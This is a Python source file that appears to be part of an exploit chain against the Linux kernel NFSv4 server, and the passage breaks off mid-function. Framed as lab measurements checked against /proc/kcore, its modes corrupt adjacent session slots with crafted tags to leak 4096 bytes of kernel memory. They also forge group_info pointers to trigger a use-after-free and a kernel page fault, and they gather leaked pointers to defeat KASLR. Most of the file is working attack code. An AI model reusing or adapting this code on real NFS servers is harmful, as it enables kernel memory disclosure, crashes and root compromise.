#!/usr/bin/env python3
"""hard_inst2.py -- empirical hardening measurements on lab instance inst-2.

Instrument only: /proc/kcore is used as ground truth on the disposable lab VM
(never inside a chain).  Every mode also reports the *remote-visible* signal
(the 4096-byte OOB read produced by replaying an armed DRC slot, or plain RPC
status codes).

Modes
  one   [n]        item 1: single-store arm.  One 100-byte copy whose tag is 64
                   bytes, tag[0]=0xFA, and the rest = corrupt_tag()'s fields
                   (uid/gid=-1, gi=GROUP_INFO, datalen@57, opcnt@61, flags@63).
                   kcore is checked for sl_status/sl_datalen/sl_opcnt/sl_flags
                   on every arm; a replay is sent only for arms whose four
                   fields all match (a wrong sl_status makes
                   nfsd4_sequence_done() run the store path ->
                   put_group_info(GROUP_INFO) -> #PF).  A two-store arm (the
                   current sequence) is measured as a control.
  onestore-oops   deliberate replay of a single-store arm (proves the failure
                   mode of a wrong sl_status; may oops one nfsd thread)
  wgi   [n]        item 2: writable-GI arm (ngroups==0 kmalloc-8 group_info
                   taken from a slot whose last cred came from AUTH_NULL)
  mid   [n]        item 3: win_base vote at mid-page arms (0xDE0 / 0x6C0),
                   unique gid_base per victim + ambiguity test with two
                   byte-identical victims
  conn  [n]        item 4: conn landing on ONE already-open socket
  owner [n]        item 5: free S/T through the owning slot's SEQUENCE store
                   (cachethis=0, seqid+1) versus the forged cr_principal kfree
  health           trivial RPC + dmesg tail

Measured constants (5.10.0-46-cloud-amd64, nfsd.ko without RANDSTRUCT):
  slot stride 0x60 (kmalloc-96, 42/page), conn/group_info stride 0x40
  payload[25..] -> Succ+0x00 ; tag[i] -> Succ+7+i ; copy starts at w+0x47
  payload = [24B RPC hdr][be32 compound status][be32 taglen][tag][pad]
            [be32 opcnt][8B op header if it fits in maxresp_cached]
  so sl_status (= be32 at Succ+4) = {taglen_b1, taglen_b2, taglen_b3, tag[0]}
  and a 64-byte tag gives sl_status = 0x000040FA, a 42-byte tag 0x00002AFA
  (nfserr_replay_cache).
"""
import argparse
import collections
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import watch_agent as W                                          # noqa: E402
from kcore import KCore                                          # noqa: E402

SLOT, CHUNK = 0x60, 0x40
GI_RO = 0xFFFFFE0000000008
REPLAY_CACHE_LE = 0xFA2A0000          # nfserr_replay_cache (11002) LE in sl_status
DATALEN = 4096
NGIDS = 14
CN_XPRT, CN_NX, CN_PR, CN_SES = 0x10, 0x18, 0x20, 0x30
XPT_USERS_CANDS = (0x1E0, 0x1D8)

_log = [None]


def L(msg=""):
    print(msg, flush=True)
    _log[0].write(msg + "\n")
    _log[0].flush()


def sname(st):
    if isinstance(st, str):
        return st
    return "%s/%s" % (st, W.STATUS.get(st, "?"))


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def canon(p):
    return 0xFFFF800000000000 <= p < 0xFFFFD00000000000


def hexs(v):
    return "%#x" % v


# ------------------------------------------------------------------ RPC layer
def csess(ch, n, sock=None):
    """CREATE_SESSION; returns (sessionid, negotiated maxreqs)."""
    sock = sock or ch.nf
    ch.csa[ch.clid] = ch.csa.get(ch.clid, 0) + 1
    st, r, _ = sock.call(F.compound(b"", [F.create_session(
        ch.clid, ch.csa[ch.clid], F.CACHED, n)]))
    st2, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("CREATE_SESSION(%d) %s" % (n, sname(st2)))
    o = ops[0][2]
    return r[o:o + 16], F.u32(r, o + 44)


def prime(ch, sid, n, uid0, gid0, ngids=NGIDS, seqid=1, cachethis=1):
    """Distinct uid and ngids gids per slot; empty tag => sl_datalen 0 => the
    priming itself writes no OOB byte."""
    ok = 0
    for i in range(n):
        gids = [gid0 + ngids * i + k for k in range(ngids)] if ngids else []
        F.CRED[0] = (uid0 + i, gids, b"h%04d" % (uid0 + i & 0xFFFF))
        try:
            st = ch.seq(sid, seqid, cachethis, i, b"", F.AUTH_UNIX)
        finally:
            F.CRED[0] = None
        if st == 0:
            ok += 1
    return ok


class Lab:
    def __init__(self, a):
        self.a = a
        self.kc = KCore()
        self.ch = W.Ch(a.host, a.port, xcheck=True)
        self.ch.carrier = self.ch.create_session(4)
        self.ch.reclaim(self.ch.carrier)
        W.setup_export(self.ch)
        self.ch.opensid = self.ch.create_session(4)
        lo, hi, _ = P.direct_seg(self.kc)
        L("[P0] physmap segment %#x-%#x (%d GiB), scan default %#x"
          % (lo, hi, (hi - lo) >> 30, P.WIN))
        L("[P0] carrier=%s opensid=%s export fh=%d bytes"
          % (self.ch.carrier.hex()[:16], self.ch.opensid.hex()[:16],
             len(self.ch.fh or b"")))

    # ---- kcore ---------------------------------------------------------
    def sess(self, sid):
        """perm_inst1.find_session scans win bytes of the physmap segment; the
        physmap base is KASLR-randomised, so retry with a wider window."""
        lo, hi, _ = P.direct_seg(self.kc)
        for win in (P.WIN, 0xA0000000, 0x100000000):
            for va in P.scan(self.kc, sid, min(win, hi - lo)):
                cand = va - P.SE_SESSIONID
                if cand < 0xFFFF800000000000:
                    continue
                try:
                    slots0 = k64(self.kc.read(cand + P.SE_SLOTS, 8), 0)
                    nxt = k64(self.kc.read(cand + P.SE_CONNS, 8), 0)
                except ValueError:
                    continue
                if not canon(slots0):
                    continue
                if not (nxt == cand + P.SE_CONNS or canon(nxt)):
                    continue
                return cand
        return None

    def slots(self, sid, n):
        s = self.sess(sid)
        if not s:
            raise RuntimeError("session %s not in kcore" % sid.hex()[:16])
        return P.map_slots(self.kc, s, n), s

    def slot(self, addr):
        return P.read_slot(self.kc, addr)

    # ---- stores / replays ---------------------------------------------
    def store(self, sid, idx, addr, tag, ct=1, flavor=F.AUTH_NULL):
        q = self.slot(addr)["seqid"] + 1
        return q, self.ch.seq(sid, q, ct, idx, tag, flavor)

    def replay(self, sid, idx, addr):
        q = self.slot(addr)["seqid"]
        try:
            st = self.ch.seq(sid, q, 1, idx, b"", F.AUTH_NULL)
        except (OSError, RuntimeError, socket.timeout) as exc:
            return q, "exc:%r" % (exc,), b"", b""
        full = self.ch.nf.full
        return q, st, (full[-DATALEN:] if len(full) >= DATALEN else b""), full

    def disarm(self, sid, idx, addr):
        return self.store(sid, idx, addr, W.Ch.disarm_tag())


def adj_pairs(m, offs=None):
    """Disjoint (w,t) index pairs with Succ(w) == t (addresses 0x60 apart)."""
    by = {x["addr"]: i for i, x in enumerate(m)}
    out, used = [], set()
    for i, x in enumerate(m):
        if offs is not None and x["off"] not in offs:
            continue
        j = by.get(x["addr"] + SLOT)
        if j is None or i in used or j in used:
            continue
        used.update((i, j))
        out.append((i, j))
    return out


def find_pair(m, off, prefer="highest"):
    """Slot index t at page offset `off` with its physical predecessor w at
    off-0x60 (same page).  prefer='highest' walks the session's slot pages
    from the highest address down (the page after the last slot page is the
    one the priming's kmalloc-64 group_infos can occupy)."""
    by = {x["addr"]: i for i, x in enumerate(m)}
    cands = []
    for i, x in enumerate(m):
        if x["off"] != off:
            continue
        w = by.get(x["addr"] - SLOT)
        if w is not None and m[w]["off"] == off - SLOT \
                and m[w]["page"] == x["page"]:
            cands.append((x["page"], w, i))
    if not cands:
        return None, None
    cands.sort(key=lambda c: c[0])
    _, w, i = (cands[-1] if prefer == "highest" else cands[0])
    return w, i


# ------------------------------------------------------------------ arm tags
def tag_one_store(gi=GI_RO, datalen=DATALEN, opcnt=1, flags=0x0E):
    """64-byte tag, tag[0]=0xFA: the audit's claimed one-store arm."""
    t = bytearray(64)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)     # cr_uid  -> Succ+0x08
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)     # cr_gid  -> Succ+0x0c
    struct.pack_into("<Q", t, 9, gi)             # gi      -> Succ+0x10
    struct.pack_into("<I", t, 57, datalen)       # -> Succ+0x40
    struct.pack_into("<H", t, 61, opcnt)         # -> Succ+0x44
    t[63] = flags                                # -> Succ+0x46
    return bytes(t)


def short42(gi, uid=0xFFFFFFFF, gid=0xFFFFFFFF):
    """42-byte tag: taglen low byte 0x2A + tag[0]=0xFA => sl_status 0x00002AFA
    (= nfserr_replay_cache), and it stops at Succ+0x3e."""
    t = bytearray(42)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, uid)
    struct.pack_into("<I", t, 5, gid)
    struct.pack_into("<Q", t, 9, gi)
    return bytes(t)


def check_armed(t):
    """The four fields the audit claims + the cred fields a replay needs."""
    return dict(status=t["status"] == REPLAY_CACHE_LE,
                datalen=t["datalen"] == DATALEN,
                opcnt=t["opcnt"] == 1,
                flags=t["flags"] == 0x0E,
                cred=(t["uid"] == 0xFFFFFFFF and t["gid"] == 0xFFFFFFFF
                      and t["gi"] == GI_RO))


def slotstr(t):
    return ("seqid=%#x status=%#010x datalen=%d opcnt=%d flags=%#04x uid=%#x"
            " gid=%#x gi=%#x flav=%d"
            % (t["seqid"], t["status"], t["datalen"], t["opcnt"], t["flags"],
               t["uid"], t["gid"], t["gi"], t["flavor"]))


# ===================================================================== item 1
def mode_one(a):
    lab = Lab(a)
    n = a.n
    arms, ctrls, got = [], [], 0
    while got < n:
        uid0 = 6000 + 200 * got
        gid0 = 0x20000000 + 0x4000 * got
        sid, mr = csess(lab.ch, 100)
        ok = prime(lab.ch, sid, mr, uid0, gid0)
        m, _ = lab.slots(sid, mr)
        pages = collections.Counter(x["page"] for x in m)
        pairs = adj_pairs(m)
        L("[one %02d] sid=%s slots=%d primed=%d pages=%d pairs=%d"
          % (got, sid.hex()[:16], mr, ok, len(pages), len(pairs)))
        if not pairs:
            continue
        for (w, t) in pairs:
            if got >= n:
                break
            taddr, waddr = m[t]["addr"], m[w]["addr"]
            before = lab.slot(taddr)
            q, st = lab.store(sid, w, waddr, tag_one_store())
            after = lab.slot(taddr)
            c = check_armed(after)
            row = dict(i=got, w=w, t=t, t_off=hexs(after["off"]), store=st,
                       q=q, checks=c, after=slotstr(after),
                       before=slotstr(before))
            arms.append(row)
            got += 1
            L("[one %02d] w=%2d t=%2d off=%#06x store=%s -> %s | %s"
              % (got - 1, w, t, after["off"], sname(st),
                 " ".join("%s=%s" % (k, "ok" if v else "NO")
                          for k, v in c.items()), slotstr(after)))
            if all(c.values()):
                qq, rst, blob, _ = lab.replay(sid, t, taddr)
                row["replay"] = dict(seqid=hexs(qq), status=rst,
                                     blob=len(blob),
                                     live=(blob == lab.kc.read(taddr + 0x47,
                                                               DATALEN)))
                L("      replay seqid=%#x -> %s blob=%d live=%s"
                  % (qq, sname(rst), len(blob), row["replay"]["live"]))
            # disarm (a GROUP_INFO cred must never reach a free path)
            lab.disarm(sid, w, waddr)
            d = lab.slot(taddr)
            row["disarmed"] = dict(gi=hexs(d["gi"]), flags=d["flags"],
                                   status=hexs(d["status"]))
            L("      disarm -> %s" % slotstr(d))

    # control: the current two-store sequence on fresh pairs
    for k in range(a.ctrl):
        uid0 = 9000 + 200 * k
        gid0 = 0x30000000 + 0x4000 * k
        sid, mr = csess(lab.ch, 100)
        prime(lab.ch, sid, mr, uid0, gid0)
        m, _ = lab.slots(sid, mr)
        pairs = adj_pairs(m, offs=(0xF60, 0xDE0, 0x6C0, 0xE40))
        if not pairs:
            continue
        w, t = pairs[0]
        taddr, waddr = m[t]["addr"], m[w]["addr"]
        q1, st1 = lab.store(sid, w, waddr, F.corrupt_tag(DATALEN))
        q2, st2 = lab.store(sid, w, waddr, F.short_tag(GI_RO))
        after = lab.slot(taddr)
        c = check_armed(after)
        qq, rst, blob, _ = lab.replay(sid, t, taddr)
        live = (blob == lab.kc.read(taddr + 0x47, DATALEN)) if blob else False
        ctrls.append(dict(k=k, t_off=hexs(after["off"]), st1=st1, st2=st2,
                          checks=c, seqid=hexs(qq), status=rst,
                          blob=len(blob), live=live, after=slotstr(after)))
        L("[ctrl %d] t_off=%#06x stores=%s/%s -> %s | replay %s blob=%d live=%s"
          % (k, after["off"], sname(st1), sname(st2),
             " ".join("%s=%s" % (kk, "ok" if v else "NO")
                      for kk, v in c.items()), sname(rst), len(blob), live))
        lab.disarm(sid, w, waddr)

    # variant B: ONE store with the 42-byte tag only (status fields reachable,
    # datalen/opcnt/flags not: tag[57] does not exist for len(tag) == 42)
    short = []
    for k in range(a.ctrl):
        uid0, gid0 = 9500 + 200 * k, 0x38000000 + 0x4000 * k
        sid, mr = csess(lab.ch, 100)
        prime(lab.ch, sid, mr, uid0, gid0)
        m, _ = lab.slots(sid, mr)
        pairs = adj_pairs(m)
        if not pairs:
            continue
        w, t = pairs[0]
        taddr, waddr = m[t]["addr"], m[w]["addr"]
        b0 = lab.slot(taddr)
        q, st = lab.store(sid, w, waddr, F.short_tag(GI_RO))
        after = lab.slot(taddr)
        short.append(dict(k=k, t_off=hexs(after["off"]), store=st, q=q,
                          before=slotstr(b0), after=slotstr(after),
                          status_ok=after["status"] == REPLAY_CACHE_LE,
                          datalen_ok=after["datalen"] == DATALEN,
                          flags_ok=after["flags"] == 0x0E,
                          changed=[i for i in range(64)
                                   if b0["raw"][i] != after["raw"][i]]))
        L("[short %d] one 42-byte tag store: %s -> %s | status_ok=%s datalen=%d"
          " flags=%#04x"
          % (k, sname(st), slotstr(after), short[-1]["status_ok"],
             after["datalen"], after["flags"]))
        lab.disarm(sid, w, waddr)

    n_ok = sum(1 for r in arms if all(r["checks"].values()))
    per = {f: sum(1 for r in arms if r["checks"][f]) for f in
           ("status", "datalen", "opcnt", "flags", "cred")}
    L("")
    L("[one] single-store arms: %d/%d with all four fields + cred"
      % (n_ok, len(arms)))
    L("[one] per-field: %s" % per)
    L("[one] status values seen: %s"
      % dict(collections.Counter(hexs(r["after_status"]) if "after_status" in r
                                 else r["after"].split("status=")[1].split()[0]
                                 for r in arms)))
    L("[one] control (two stores): %d/%d armed + replayed 4096 live bytes"
      % (sum(1 for c in ctrls if all(c["checks"].values())
             and c["blob"] == DATALEN and c["live"]), len(ctrls)))
    L("[one] variant B (one 42-byte tag): status_ok=%d/%d datalen_ok=%d/%d"
      % (sum(1 for c in short if c["status_ok"]), len(short),
         sum(1 for c in short if c["datalen_ok"]), len(short)))
    L("[one] byte map: sl_status(be32@Succ+4) = {taglen_b1,taglen_b2,"
      "taglen_b3,tag[0]}; L=64 -> 0x000040FA, L=42 -> 0x00002AFA, L=58 ->"
      " 0x00003AFA; sl_datalen@Succ+0x40 needs tag[57] i.e. L>=58")
    with open(a.json, "w") as fh:
        json.dump(dict(arms=arms, ctrls=ctrls, short=short, n_ok=n_ok,
                       per_field=per), fh, indent=1)
    return 0


# ============================================== item 1 failure mode (deliberate)
def mode_onestore_oops(a):
    """Deliberately replay a single-store arm whose sl_status is not
    nfserr_replay_cache.  nfsd4_sequence_done() then runs the store path and
    free_svc_cred() -> put_group_info(GROUP_INFO) faults on the read-only IDT
    page.  This can kill the serving nfsd thread."""
    lab = Lab(a)
    sid, mr = csess(lab.ch, 100)
    prime(lab.ch, sid, mr, 7000, 0x40000000)
    m, _ = lab.slots(sid, mr)
    pairs = adj_pairs(m, offs=(0xF60, 0xDE0, 0x6C0, 0xE40, 0x780))
    w, t = pairs[0]
    taddr, waddr = m[t]["addr"], m[w]["addr"]
    q, st = lab.store(sid, w, waddr, tag_one_store())
    after = lab.slot(taddr)
    L("[oops] arm w=%d t=%d : %s" % (w, t, slotstr(after)))
    L("[oops] checks %s" % check_armed(after))
    L("[oops] now replaying seqid=%#x on t (expected: server-side #PF in"
      " nfsd4_sequence_done+0xb4, no reply)" % after["seqid"])
    t0 = time.time()
    qq, rst, blob, full = lab.replay(sid, t, taddr)
    L("[oops] replay -> status=%s blob=%d bytes (%.1fs)"
      % (sname(rst), len(blob), time.time() - t0))
    # health probe on a fresh socket
    time.sleep(2)
    try:
        probe = W.RPC(a.host, a.port, timeout=6)
        cid = lab.ch.exchange_id(probe)
        sid2, mr2 = csess(lab.ch, 1, sock=probe)
        L("[oops] fresh CREATE_SESSION after the replay -> %s slots=%d OK"
          % (sid2.hex()[:16], mr2))
    except Exception as exc:
        L("[oops] fresh CREATE_SESSION failed: %r" % (exc,))
    L("[oops] dmesg tail:")
    os.system("dmesg | tail -6 | sed 's/^/[oops]   /'")
    with open(a.json, "w") as fh:
        json.dump(dict(armed=slotstr(after), checks=check_armed(after),
                       status=rst, blob=len(blob)), fh, indent=1)
    return 0


# ===================================================================== item 2
def gi8(kc, addr):
    raw = kc.read(addr, 8)
    return dict(addr=addr, usage=k32(raw, 0), ngroups=k32(raw, 4), raw=raw)


def mode_wgi(a):
    """Writable-GI arm: cr_group_info := a live group_info with ngroups == 0
    (kmalloc-8, from a slot whose last cred came from AUTH_NULL)."""
    lab = Lab(a)
    ch, kc = lab.ch, lab.kc
    out = dict(freed=None, replay=None, store=None, after=None, uaf=None)

    # 1. a throwaway session B; slot 0 gets an AUTH_NULL cred (gc=kmalloc-8)
    sidB, mrB = csess(ch, 4)
    Baddr = P.slot_addr(kc, lab.sess(sidB), 0)
    W0slot = None
    for attempt in range(4):
        q, st = lab.store(sidB, 0, Baddr, b"", ct=0)
        b = lab.slot(Baddr)
        if canon(b["gi"]) and not (GI_RO <= b["gi"] < GI_RO + 0x1000):
            W0slot = b
            break
        L("[wgi] slot B0 gi=%#x not usable (%s), retry" % (b["gi"], sname(st)))
    if not W0slot:
        raise RuntimeError("no AUTH_NULL group_info on B0")
    W0 = W0slot["gi"]
    g0 = gi8(kc, W0)
    same = W0slot["uid"] == 0xFFFFFFFF and W0slot["gid"] == 0xFFFFFFFF
    out["w"] = dict(addr=hexs(W0), usage=g0["usage"], ngroups=g0["ngroups"],
                    slot=slotstr(W0slot), authnull_uid=same,
                    raw=g0["raw"].hex())
    L("[wgi] W0=%#x (slot B0 %s) usage=%d ngroups=%d raw=%s"
      % (W0, slotstr(W0slot), g0["usage"], g0["ngroups"], g0["raw"].hex()))
    if g0["ngroups"] != 0 or g0["usage"] != 1 or not same:
        L("[wgi] [!] W0 is not the expected {usage=1, ngroups=0, uid/gid=-1}")

    # 2. victim session A with an adjacent pair; arm t with gi = W0
    sid, mr = csess(ch, 100)
    prime(ch, sid, mr, 7600, 0x50000000)
    m, sessA = lab.slots(sid, mr)
    pairs = adj_pairs(m, offs=(0xF60, 0xDE0, 0x6C0, 0xE40, 0x780))
    w, t = pairs[0]
    taddr, waddr = m[t]["addr"], m[w]["addr"]
    q1, st1 = lab.store(sid, w, waddr, F.corrupt_tag(DATALEN))
    q2, st2 = lab.store(sid, w, waddr, short42(W0))
    after = lab.slot(taddr)
    out["armed"] = slotstr(after)
    g0b = gi8(kc, W0)
    L("[wgi] arm stores %s/%s -> %s" % (sname(st1), sname(st2), slotstr(after)))
    L("[wgi] W0 usage after arm = %d (no reference taken by the OOB copy)"
      % g0b["usage"])
    out["usage_after_arm"] = g0b["usage"]
    L("[wgi] armed slot raw: prin=%#x rawp=%#x targ=%#x gss=%#x"
      % (after["prin"], after["rawp"], after["targ"], after["gss"]))
    L("[wgi] armed slot bytes 0x18..0x50: %s" % after["raw"][0x18:0x50].hex())
    if a.dry:
        L("[wgi] --dry: stopping before the store path")
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1)
        return 0

    # 3. (a) does the replay still pass same_creds (uid/gid -1, ngroups 0)?
    qq, rst, blob, _ = lab.replay(sid, t, taddr)
    live = (blob == kc.read(taddr + 0x47, DATALEN)) if blob else False
    out["replay"] = dict(seqid=hexs(qq), status=rst, blob=len(blob),
                         live=live)
    L("[wgi] (a) replay seqid=%#x -> %s blob=%d live=%s"
      % (qq, sname(rst), len(blob), live))

    # 4. (b) a deliberate NON-replay SEQUENCE (seqid+1) on the armed slot:
    #    store path -> free_svc_cred -> put_group_info(W0) 1->0 -> groups_free
    before = kc.read(W0, 0x40) if False else kc.read(W0, 8)
    q3, st3 = lab.store(sid, t, taddr, b"", ct=0)
    after2 = lab.slot(taddr)
    w0c = gi8(kc, W0)
    newgi = kc.read(after2["gi"], 8) if after2["gi"] else b""
    out["store"] = dict(seqid=hexs(q3), status=st3, slot=slotstr(after2),
                        w_raw=w0c["raw"].hex(),
                        new_gi=hexs(after2["gi"]),
                        new_gi_hdr=newgi.hex())
    L("[wgi] (b) store on t seqid=%#x -> %s ; t now %s"
      % (q3, sname(st3), slotstr(after2)))
    L("[wgi]     W0 after the store: %s (freepointer at +0 = freed once)"
      % w0c["raw"].hex())
    L("[wgi]     t's new gi=%#x hdr=%s" % (after2["gi"], newgi.hex()))

    # 5. (c) what breaks: slot B0 still points at the freed W0
    b0 = lab.slot(Baddr)
    out["uaf"] = dict(b0=slotstr(b0), w_raw=w0c["raw"].hex())
    L("[wgi] (c) B0 still points at the freed W0: gi=%#x ; W0+0 = %s"
      % (b0["gi"], w0c["raw"].hex()))
    L("[wgi]     a store on B0 would atomic_dec() the freelist pointer at"
      " W0+0 (corrupting kmalloc-8), and a groups_alloc(0) later pops it")
    if a.try_uaf:
        pre = kc.read(W0, 8)
        q4, st4 = lab.store(sidB, 0, Baddr, b"", ct=0)
        post = kc.read(W0, 8)
        out["uaf"]["probe"] = dict(status=st4, pre=pre.hex(), post=post.hex())
        L("[wgi]     store on B0 -> %s ; W0+0 %s -> %s"
          % (sname(st4), pre.hex(), post.hex()))
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1)
    return 0


def mode_wgi1(a):
    """item 2, variant 0: ONE-store arm (64-byte tag, tag[0]=0xFA) with a
    writable ngroups==0 group_info.  sl_status stays 0x000040FA, so the replay
    takes the *store* path -- but every object that path frees is now safe
    (8-byte group_info + zero principals), so the 4096-byte blob is still
    encoded and sent, and the slot becomes single-use."""
    lab = Lab(a)
    ch, kc = lab.ch, lab.kc
    out = {}
    sidB, mrB = csess(ch, 4)
    Baddr = P.slot_addr(kc, lab.sess(sidB), 0)
    for _ in range(4):
        q, st = lab.store(sidB, 0, Baddr, b"", ct=0)
        b = lab.slot(Baddr)
        if canon(b["gi"]) and not (GI_RO <= b["gi"] < GI_RO + 0x1000):
            break
    W0 = b["gi"]
    L("[wgi1] B0 gi=%#x usage=%d ngroups=%d" % (W0, k32(kc.read(W0, 8), 0),
                                                k32(kc.read(W0, 8), 4)))
    sid, mr = csess(ch, 100)
    prime(ch, sid, mr, 7800, 0x60000000)
    m, _ = lab.slots(sid, mr)
    pair = None
    for x in sorted(m, key=lambda y: -y["off"]):
        w0, t0 = find_pair(m, x["off"], "highest")
        if t0 is not None:
            pair = (w0, t0)
            break
    w, t = pair
    taddr, waddr = m[t]["addr"], m[w]["addr"]
    q, st = lab.store(sid, w, waddr, tag_one_store(gi=W0))
    after = lab.slot(taddr)
    L("[wgi1] one-store arm (%s) w=%d t=%d -> %s" % (sname(st), w, t,
                                                     slotstr(after)))
    L("[wgi1] checks %s ; prin=%#x rawp=%#x targ=%#x"
      % (check_armed(after), after["prin"], after["rawp"], after["targ"]))
    out["arm"] = dict(store=st, slot=slotstr(after), checks=check_armed(after),
                      targ=hexs(after["targ"]))
    live = False
    t0 = time.time()
    qq, rst, blob, _ = lab.replay(sid, t, taddr)
    pre_ok = None
    if blob:
        live = blob == kc.read(taddr + 0x47, DATALEN)
    L("[wgi1] replay seqid=%#x -> %s blob=%d live=%s (%.1fs)"
      % (qq, sname(rst), len(blob), live, time.time() - t0))
    post = lab.slot(taddr)
    w0 = kc.read(W0, 8)
    newg = kc.read(post["gi"], 8) if post["gi"] else b""
    L("[wgi1] after: slot %s ; W0+0=%s ; new gi=%#x hdr=%s"
      % (slotstr(post), w0.hex(), post["gi"], newg.hex()))
    out["replay"] = dict(seqid=hexs(qq), status=rst, blob=len(blob), live=live,
                         slot_after=slotstr(post), w0=w0.hex(),
                         new_gi=hexs(post["gi"]), new_gi_hdr=newg.hex())
    # second replay: the slot has been consumed by the store path
    qq2, rst2, blob2, _ = lab.replay(sid, t, taddr)
    L("[wgi1] second replay seqid=%#x -> %s blob=%d (single-use confirmed if 0)"
      % (qq2, sname(rst2), len(blob2)))
    out["replay2"] = dict(seqid=hexs(qq2), status=rst2, blob=len(blob2))
    # B0 still references the freed W0
    b0 = lab.slot(Baddr)
    L("[wgi1] UAF: B0 gi=%#x (freed=%s) ; a store/destroy of session B would"
      " put_group_info() a freed 8-byte object"
      % (b0["gi"], b0["gi"] == W0 and k32(w0, 0) == 0))
    out["uaf"] = dict(b0_gi=hexs(b0["gi"]), w0=w0.hex())
    os.system("dmesg | tail -3 | sed 's/^/[wgi1]   /'")
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1)
    return 0


# ===================================================================== item 3
def gi_chunks(blob, base, ngids=NGIDS):
    return [g for g in W.gi_scan(blob, {base: "x"}, ngids) if g["base"] == base]


def vote_base(blob, base, uid0, ngids=NGIDS):
    """Leak-only win_base vote: each visible slot record carries
    cr_group_info = P (absolute) and its own index i (uid0+i); the matching
    group_info (gids encode i) is visible at offset o; win_base = P - o."""
    recs, j = [], 0
    while j <= 80:
        r = W.slot_rec(blob, 0x19 + SLOT * j)
        if not r:
            break
        recs.append(r)
        j += 1
    gis = gi_chunks(blob, base, ngids)
    votes = collections.Counter()
    pairs = 0
    for r in recs:
        i = r["uid"] - uid0
        for g in gis:
            if g["idx"] == i:
                votes[r["gi"] - g["o"]] += 1
                pairs += 1
    cand = []
    for wb, nv in votes.most_common():
        off = (wb - 0x47) & 0xFFF
        if off % SLOT:
            continue
        if any((wb + g["o"]) % CHUNK for g in gis):
            continue
        cand.append((wb, nv))
    return dict(J=len(recs), recs=[dict(off=hexs(x["o"]), uid=x["uid"],
                                       gi=hexs(x["gi"])) for x in recs],
                ngi=len(gis), gis=[dict(o=hexs(g["o"]), idx=g["idx"])
                                   for g in gis],
                pairs=pairs, votes={hexs(k): v for k, v in votes.items()},
                cand=[(hexs(k), v) for k, v in cand])


def precond(lab, m, t, gid0, uid0=None, ngids=NGIDS):
    """Exact precondition for a leak-only win_base vote, computed from kcore
    before any OOB write: >=2 visible slot records of the session above the
    anchor whose own 14-gid group_info sits inside the visible part of the next
    page.  This is exactly what the blob can show (same address range)."""
    kc = lab.kc
    taddr = m[t]["addr"]
    wb = taddr + 0x47
    nxt = (0x1000 - (wb & 0xFFF)) & 0xFFF
    vis = DATALEN - nxt
    np_ = (taddr & ~0xFFF) + 0x1000
    img = kc.read(np_, 0x1000)
    ngis, vis_gis, all_gis = 0, [], 0
    for o in range(0, 0x1000 - CHUNK + 1, CHUNK):
        g = W.gi_try(img, o, {gid0: "x"}, ngids)
        if g:
            all_gis += 1
            if o < vis:
                ngis += 1
                vis_gis.append(g["idx"])
    slots = [x for x in m if x["page"] == m[t]["page"]
             and x["off"] > m[t]["off"]]
    pairs, foreign = [], 0
    for x in slots:
        g = x["gi"]
        if g and (g & ~0xFFF) == np_ and (g & 0xFFF) < vis:
            o = g & 0xFFF
            hdr = img[o:o + 8]
            if len(hdr) < 8 or k32(hdr, 4) != ngids or k32(hdr, 0) != 1:
                continue
            gg = W.gi_try(img, o, {gid0: "x"}, ngids)
            if gg and gg["idx"] == x["uid"] - uid0:
                pairs.append((x["off"], o))
            else:
                foreign += 1
    return dict(nxt=nxt, vis=vis, np=hexs(np_), nslots=len(slots), ngis=ngis,
                pairs=len(pairs), vis_gis=vis_gis, pairs_off=pairs[:6],
                foreign=foreign, all_gis=all_gis,
                kind=W.page_kind_of(img, {gid0: "x"})[0])


def arm_vote(lab, a, sid, m, w, t, gid0, uid0):
    """Arm t (two stores), replay, vote; the OOB write happens here only."""
    kc = lab.kc
    taddr, waddr = m[t]["addr"], m[w]["addr"]
    lab.store(sid, w, waddr, F.corrupt_tag(DATALEN))
    lab.store(sid, w, waddr, F.short_tag(GI_RO))
    after = lab.slot(taddr)
    truth = taddr + 0x47
    pre = kc.read(truth, DATALEN)
    qq, rst, blob, _ = lab.replay(sid, t, taddr)
    post = kc.read(truth, DATALEN)
    nd = [i for i in range(min(len(blob), DATALEN)) if blob[i] != pre[i]]
    row = dict(status=rst, blob=len(blob), armed=slotstr(after),
               truth=hexs(truth), off=hexs(after["off"]), w=w, t=t,
               live_pre=bool(blob) and blob == pre,
               live_post=bool(blob) and blob == post,
               ndiff_pre=len(nd), diff_pre=nd[:12],
               ndiff_post=sum(1 for i in range(min(len(blob), DATALEN))
                              if blob[i] != post[i]))
    if blob:
        v = vote_base(blob, gid0, uid0)
        row.update(vote=v, truth_votes=v["votes"].get(hexs(truth), 0),
                   agree2=bool(v["cand"]) and v["cand"][0][1] >= 2,
                   top=v["cand"][0][0] if v["cand"] else None,
                   n_cand=len(v["cand"]),
                   top_eq_truth=bool(v["cand"]) and v["cand"][0][0] ==
                   hexs(truth),
                   unique_max=bool(v["cand"]) and (len(v["cand"]) == 1 or
                                                   v["cand"][0][1] >
                                                   v["cand"][1][1]),
                   np_gis=len(gi_chunks(blob, gid0)), J=v["J"])
    try:
        lab.disarm(sid, w, waddr)
    except Exception:
        pass
    return row


def mode_mid(a):
    """Every window (session x target page x offset) is checked against the
    precondition first (kcore only); only precondition-positive windows are
    armed.  Reports the yield per window and, for armed windows, whether the
    leak-only vote agrees with kcore truth."""
    lab = Lab(a)
    offs = [int(x, 0) for x in a.offs.split(",")]
    rows = []
    win = collections.Counter()
    armed = collections.Counter()
    if a.pre:
        t0 = time.time()
        nps = max(1, a.pre // a.nsess)
        for i in range(nps):
            try:
                gsid, gmr = csess(lab.ch, a.nsess)
                prime(lab.ch, gsid, gmr, 40000 + 200 * i,
                      0x20000000 + 0x8000 * i)
            except (OSError, RuntimeError) as exc:
                L("[mid] pre-spray aborted: %r" % (exc,))
                break
        L("[mid] pre-spray: %d sessions x %d slots in %.1fs"
